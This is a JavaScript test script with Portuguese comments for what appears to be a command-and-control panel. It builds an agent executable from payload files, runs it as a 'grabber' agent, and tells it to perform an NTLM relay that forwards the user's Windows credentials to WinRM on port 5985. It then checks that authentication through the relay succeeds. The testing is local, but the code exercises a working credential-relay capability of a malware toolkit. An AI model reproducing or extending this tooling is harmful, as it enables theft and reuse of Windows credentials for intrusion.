// language: JavaScript (ESM), file: painel/tools/test-relay-winrm.mjs
// Relay real: cliente (credencial do usuário) -> relé do agente -> WinRM 5985.
// Se o WinRM autenticar através do relé, o cliente recebe 405 (não 401).

import { spawn, spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8810 + Math.floor(Math.random() * 8);
const ESCUTA = 8860 + Math.floor(Math.random() * 8);
const TOKEN = 'wr' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-wr-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  // WinRM precisa estar no ar como alvo NTLM real; se nao, pula sem falhar.
  const sonda = spawnSync('powershell', ['-NoProfile', '-Command',
    "(Test-NetConnection -ComputerName 127.0.0.1 -Port 5985 -InformationLevel Quiet)"], { encoding: 'utf8', timeout: 20000 });
  if (!/True/i.test(sonda.stdout || '')) {
    console.log('  --   WinRM indisponivel: teste pulado');
    return;
  }
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'RelayWinRM', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const processo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    const pedido = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'ntlm_relay', payload: { listen: ESCUTA, host: '127.0.0.1', target_port: 5985, timeout_ms: 30000 } }),
    });
    const rid = pedido.corpo && pedido.corpo.request_id;
    await esperar(1500);
    const ps = spawnSync('powershell', ['-NoProfile', '-Command',
      `try { (Invoke-WebRequest -Uri http://127.0.0.1:${ESCUTA}/wsman -UseDefaultCredentials -UseBasicParsing -TimeoutSec 15).StatusCode } catch { $_.Exception.Response.StatusCode.value__ }`],
      { encoding: 'utf8', timeout: 25000 });
    const status = (ps.stdout || '').trim();
    let resultado = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { resultado = r.corpo; break; }
    }
    check('relé respondeu', Boolean(resultado && resultado.ok), resultado ? JSON.stringify(resultado).slice(0, 140) : 'sem resposta');
    check('cliente autenticou pelo relé (405, não 401)', status === '405' || status === '200', 'status ' + status);
    try { processo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
